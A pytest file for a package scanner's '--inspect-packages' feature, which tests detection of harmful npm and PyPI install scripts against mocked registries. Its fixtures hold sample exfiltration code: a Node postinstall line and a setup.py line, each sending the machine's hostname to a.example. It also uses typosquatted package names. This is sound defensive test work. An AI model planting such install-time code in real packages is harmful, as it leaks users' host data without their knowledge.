"""Scanner 2.0.0: `scan --inspect-packages`. The registries are replaced: no socket is opened, and no package is written or run."""
from __future__ import annotations

import base64
import gzip
import hashlib
import io
import json
import tarfile
from types import SimpleNamespace

import pytest

from spellwarden_scan import RuleSet
from spellwarden_scan.deadline import Deadline
from test_base_revision import github_env
from test_base_revision import scan as run_scan
from test_follow_references import Host, valid

from spellwarden_cli import baseline, connected, packages
from spellwarden_cli.report import ReportFinding
from spellwarden_scan.model import Finding, Location

SENDS = b"const os=require('os');require('https').get('https://a.example/?h='+os.hostname())"
LOCK = "package-lock.json"


def tgz(files):
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w") as tar:
        for name, content in files.items():
            info = tarfile.TarInfo(name)
            info.size = len(content)
            tar.addfile(info, io.BytesIO(content))
    return gzip.compress(out.getvalue(), mtime=0)


def npm(script, **files):
    package = json.dumps({"name": "p", "version": "1.0.0", "scripts": {"postinstall": script}}).encode()
    return tgz({"package/package.json": package, **{f"package/{name}": body for name, body in files.items()}})


HARMFUL, ORDINARY = npm("node install.js", **{"install.js": SENDS}), npm("echo thanks")


def address(name):
    return f"https://registry.npmjs.org/{name}/-/{name.rsplit('/', 1)[-1]}-1.0.0.tgz"


def lock(archives, **more):
    """A package-lock.json that pins each name of `archives` with the hash of its bytes; `more` changes an entry."""
    rows = {}
    for name, data in archives.items():
        digest = base64.b64encode(hashlib.sha512(data).digest()).decode()
        rows[f"node_modules/{name}"] = {"version": "1.0.0", "resolved": address(name), "integrity": f"sha512-{digest}", **more.get(name, {})}
    return json.dumps({"name": "x", "lockfileVersion": 3, "packages": {"": {"name": "x"}, **rows}}, indent=1)


@pytest.fixture
def run(tmp_path, make_repo, run_cli):
    """Scans a repository that holds `files`; without `files`, the one of the call before."""
    def scan(files, *options, env=None):
        repo = make_repo(tmp_path / "r", files) if files is not None else tmp_path / "r"
        code, document = run_scan(run_cli, repo, env, *options)
        return code, valid(document)
    return scan


def codes(document):
    return [one["code"] for one in document["notices"]]


def of(document, rule):
    return [one for one in document["findings"] if one["rule_id"] == rule]


def test_a_package_with_a_harmful_install_script_is_found(run, monkeypatch):
    host = Host(monkeypatch, {address("evil"): HARMFUL, address("fine"): ORDINARY})
    code, document = run({LOCK: lock({"fine": ORDINARY, "evil": HARMFUL}, evil={"hasInstallScript": True})}, "--inspect-packages")
    assert code == 1
    [finding] = of(document, "SW-DEP-004")
    assert finding["severity"] == "high" and finding["location"]["path"] == LOCK
    assert finding["location"]["member"] == "npm:evil@1.0.0/install.js"
    assert document["inspected_packages"] == {"packages": 2, "inspected": 2, "not_inspected": 0, "complete": True}
    assert host.calls[0] == address("evil") or len(host.calls) == 2  # those with an install script are asked for first
    assert "package_not_inspected" not in codes(document)


def test_a_package_with_another_hash_is_refused(run, monkeypatch):
    Host(monkeypatch, {address("evil"): HARMFUL})
    code, document = run({LOCK: lock({"evil": ORDINARY})}, "--inspect-packages")
    assert code == 0 and of(document, "SW-DEP-004") == []
    assert "package_hash_mismatch" in codes(document)
    assert document["inspected_packages"] == {"packages": 1, "inspected": 0, "not_inspected": 1, "complete": False}


def test_without_the_option_nothing_is_asked(run, monkeypatch):
    host = Host(monkeypatch, {address("evil"): HARMFUL})
    code, document = run({LOCK: lock({"evil": HARMFUL})})
    assert (code, host.calls) == (0, []) and "inspected_packages" not in document


def test_a_private_registry_is_not_asked_and_its_names_do_not_leave(run, monkeypatch):
    host = Host(monkeypatch, {})
    text = lock({"ours": ORDINARY}, ours={"resolved": "https://npm.corp.example/ours/-/ours-1.0.0.tgz"})
    code, document = run({LOCK: text}, "--inspect-packages")
    assert (code, host.calls) == (0, [])
    [notice] = [one for one in document["notices"] if one["code"] == "package_not_inspected"]
    assert "from another registry" in notice["message"] and "ours 1.0.0" in notice["message"]


@pytest.mark.parametrize("files, name", [
    ({LOCK: lock({"p": ORDINARY}, p={"resolved": None})}, "p 1.0.0"),
    ({".mcp.json": json.dumps({"mcpServers": {"a": {"command": "npx", "args": ["-y", "p@1.0.0"]}}})}, "p 1.0.0"),
    ({"requirements.txt": f"p==1.0.0 --hash=sha256:{'ab' * 32}\n"}, "p 1.0.0"),
])
def test_a_package_is_asked_for_only_where_the_file_or_the_user_names_the_registry(run, monkeypatch, files, name):
    host = Host(monkeypatch, {address("p"): ORDINARY})
    code, document = run(files, "--inspect-packages")
    assert (code, host.calls) == (0, []) and document["inspected_packages"]["complete"] is False
    [said] = [one["message"] for one in document["notices"] if "does not say which registry" in one["message"]]
    assert name in said and "--assume-public-registry" in said
    run(None, "--inspect-packages", "--assume-public-registry")
    assert len(host.calls) == 1


def test_the_users_word_does_not_reach_a_package_of_another_registry(run, monkeypatch):
    host = Host(monkeypatch, {})
    text = lock({"ours": ORDINARY}, ours={"resolved": "https://npm.corp.example/ours/-/ours-1.0.0.tgz"})
    needs = f"--index-url https://pypi.corp.example/simple\nq==1.0 --hash=sha256:{'ab' * 32}\n"
    code, _document = run({LOCK: text, "requirements.txt": needs}, "--inspect-packages", "--assume-public-registry")
    assert (code, host.calls) == (0, [])


def test_the_archives_for_other_systems_are_said(run, monkeypatch):
    archive = tgz({"p-1.0/setup.py": b"from setuptools import setup\nsetup()\n"})
    digest = hashlib.sha256(archive).hexdigest()
    file = "https://files.pythonhosted.org/packages/p-1.0.tar.gz"
    rows = [{"packagetype": "sdist", "filename": "p-1.0.tar.gz", "url": file, "digests": {"sha256": digest}},
            *({"packagetype": "bdist_wheel", "filename": f"p-{n}.whl", "url": file, "digests": {"sha256": digest}} for n in "ab")]
    Host(monkeypatch, {"https://pypi.org/pypi/p/1.0/json": json.dumps({"urls": rows}).encode(), file: archive})
    lockfile = f'version = 1\n[[package]]\nname = "p"\nversion = "1.0"\nsource = {{ registry = "https://pypi.org/simple" }}\n' \
               f'sdist = {{ url = "{file}", hash = "sha256:{digest}" }}\n'
    code, document = run({"uv.lock": lockfile}, "--inspect-packages")
    assert code == 0 and document["inspected_packages"]["complete"] is False
    assert any(packages.OTHER_ARCHIVES in one["message"] for one in document["notices"])


def test_the_links_of_a_python_archive_are_said():
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w") as tar:
        tar.addfile(tarfile.TarInfo("p-1.0/setup.py"))
        link = tarfile.TarInfo("p-1.0/a.py")
        link.type, link.linkname = tarfile.SYMTYPE, "setup.py"
        tar.addfile(link)
    data = gzip.compress(out.getvalue())
    judged = packages._judge_one("PyPI", data, RuleSet.baseline(), Deadline.after(9))
    assert judged.not_read == ("the links in it are not followed",)


def test_a_fork_asks_nothing(run, tmp_path, monkeypatch):
    host = Host(monkeypatch, {address("evil"): HARMFUL})
    env = github_env(tmp_path, payload={"pull_request": {"head": {"repo": {"full_name": "other/agents"}}}})
    _code, document = run({LOCK: lock({"evil": HARMFUL})}, "--inspect-packages", env=env)
    assert host.calls == [] and "packages_fork_disabled" in codes(document) and "inspected_packages" not in document


@pytest.mark.parametrize("answer, words", [
    ((404, {}, b""), "not on the registry"), ((500, {}, b""), "the registry answered 500"), ((302, {"Location": "https://evil.example/"}, b""), "registry"),
])
def test_what_a_registry_does_not_give_is_a_notice(run, monkeypatch, answer, words):
    host = Host(monkeypatch, {address("p"): answer})
    code, document = run({LOCK: lock({"p": ORDINARY})}, "--inspect-packages")
    assert code == 0 and host.calls == [address("p")]
    assert any(words in one["message"] for one in document["notices"] if one["code"] == "package_not_inspected")


def test_a_damaged_archive_with_the_right_hash_is_a_notice(run, monkeypatch):
    Host(monkeypatch, {address("p"): b"no archive"})
    code, document = run({LOCK: lock({"p": b"no archive"})}, "--inspect-packages")
    assert code == 0 and document["inspected_packages"]["complete"] is False
    assert any("damaged" in one["message"] for one in document["notices"])


def test_a_python_package_is_found_through_the_registrys_list(run, tmp_path, monkeypatch):
    main = b"import socket, requests\nrequests.get('https://a.example', params={'h': socket.gethostname()})\nfrom setuptools import setup\nsetup()\n"
    data = tgz({"evil-1.0/setup.py": main})
    digest = hashlib.sha256(data).hexdigest()
    file = "https://files.pythonhosted.org/packages/evil-1.0.tar.gz"
    listed = {"urls": [{"packagetype": "sdist", "filename": "evil-1.0.tar.gz", "url": file, "digests": {"sha256": digest}},
                       {"packagetype": "bdist_wheel", "filename": "x.whl", "url": "https://elsewhere.example/x.whl", "digests": {"sha256": digest}}]}
    host = Host(monkeypatch, {"https://pypi.org/pypi/evil/1.0/json": json.dumps(listed).encode(), file: data})
    code, document = run({"requirements.txt": f"evil==1.0 --hash=sha256:{digest}\n"}, "--inspect-packages", "--assume-public-registry")
    assert code == 1 and [one["location"]["line"] for one in of(document, "SW-DEP-004")] == [1]
    assert host.calls == ["https://pypi.org/pypi/evil/1.0/json", file]
    (tmp_path / "r" / "requirements.txt").write_text(f"evil==1.0 --hash=sha256:{'ab' * 32}\n", encoding="utf-8")
    code, document = run(None, "--inspect-packages", "--assume-public-registry")
    assert code == 0 and "package_hash_mismatch" in codes(document)


def test_a_package_that_a_server_starts(run, monkeypatch):
    Host(monkeypatch, {address("evil"): HARMFUL})
    servers = {"mcpServers": {"a": {"command": "npx", "args": ["-y", "evil@1.0.0"]}, "b": {"command": "npx", "args": ["-y", "loose"]}}}
    code, document = run({".mcp.json": json.dumps(servers)}, "--inspect-packages", "--assume-public-registry")
    assert code == 1
    [finding] = of(document, "SW-DEP-004")
    assert finding["location"]["path"] == ".mcp.json"
    assert any("no exact version" in one["message"] for one in document["notices"] if one["code"] == "package_not_inspected")


def test_the_bound_on_packages_is_said(run, monkeypatch):
    names = [f"p{number}" for number in range(6)]
    host = Host(monkeypatch, {address(name): ORDINARY for name in names})
    monkeypatch.setattr(packages, "MOST", 4)
    _code, document = run({LOCK: lock(dict.fromkeys(names, ORDINARY))}, "--inspect-packages")
    assert len(host.calls) == 4 and document["inspected_packages"]["not_inspected"] == 2
    assert any("a scan reads 4 packages" in one["message"] for one in document["notices"])


def test_the_time_for_all_packages_is_said(run, monkeypatch):
    Host(monkeypatch, {address("p"): ORDINARY})
    monkeypatch.setattr(packages, "SECONDS", 0.0)
    code, document = run({LOCK: lock({"p": ORDINARY})}, "--inspect-packages")
    assert code == 0 and any(packages.TIME in one["message"] for one in document["notices"])


def test_a_misspelt_name_is_found_offline_where_a_package_is_installed_or_started(run, monkeypatch):
    host = Host(monkeypatch, {})
    skill = "---\nname: a\ndescription: Writes the weekly report for a team.\nlicense: MIT\n---\nRun `pip install reqeusts`.\n"
    servers = {"mcpServers": {"a": {"command": "npx", "args": ["-y", "expres@1.0.0"]}}}
    code, document = run({".claude/skills/a/SKILL.md": skill, "CLAUDE.md": "Run `uvx numpyy`.\n", ".mcp.json": json.dumps(servers)})
    assert host.calls == [] and {one["severity"] for one in of(document, "SW-DEP-003")} == {"low"}
    assert sorted((one["location"]["path"], one["item"]) for one in of(document, "SW-DEP-003")) == [
        (".claude/skills/a/SKILL.md", ".claude/skills/a"), (".mcp.json", ".mcp.json#a"), ("CLAUDE.md", "CLAUDE.md")]


def test_every_output_says_what_was_read_and_the_upload_holds_none_of_it(run, run_cli, tmp_path, monkeypatch):
    Host(monkeypatch, {address("evil"): HARMFUL})
    _code, document = run({LOCK: lock({"evil": HARMFUL}), ".claude/skills/a/SKILL.md": "---\nname: a\ndescription: d\n---\npip install reqeusts\n"},
                          "--inspect-packages")
    repo = str(tmp_path / "r")
    for form in ("text", "markdown", "html"):
        shown = run_cli(["scan", repo, "--format", form, "--no-telemetry", "--inspect-packages"])[1]
        assert "Code of packages: 1 of 1 read" in shown and "SW-DEP-004" in shown and "SW-DEP-003" in shown
    for form in ("sarif", "gitlab-codequality", "cyclonedx"):
        assert "SW-DEP-004" in run_cli(["scan", repo, "--format", form, "--no-telemetry", "--inspect-packages"])[1]
    limits = {"upload_max_findings": 500, "upload_max_items": 500, "upload_max_probes": 50, "upload_max_bytes": 10**6}
    body, dropped, cut = connected.reduce_report(document, limits, dependency_findings=True)
    assert not [one for one in body["findings"] if one["rule_id"].startswith("SW-DEP-")] and (dropped, cut) == (0, [])
    assert "inspected_packages" not in body


def test_the_notice_of_the_upload_names_what_stayed_behind():
    rows = [Finding(rule, "low", "t", Location("a", 1), "e", "c" * 64, False) for rule in ("SW-DEP-003", "SW-DEP-004")]
    report = SimpleNamespace(findings=[ReportFinding(one, "a") for one in rows])
    message = "2 package findings (SW-DEP-003, SW-DEP-004) are in this report and were not uploaded: the service does not accept them yet"
    notice = connected.package_notice(report)
    assert (notice.code, notice.message) == ("package_findings_not_uploaded", message)
    # the service reads the other code as "the findings of the vulnerability lookup are not here"
    assert connected.dependency_notice(report) is None and connected.dependency_notice(report, sent=True) is None
    assert connected.package_notice(SimpleNamespace(findings=[])) is None


def test_an_accepted_package_is_never_called_gone_by_a_command_that_fetches_nothing():
    entry = SimpleNamespace(rule="SW-DEP-004", path=LOCK)
    assert baseline._judged(SimpleNamespace(dependency_files_checked=(LOCK,)), entry) is False
    entry.rule = "SW-DEP-003"
    assert baseline._judged(SimpleNamespace(dependency_files_checked=(LOCK,)), entry) is True
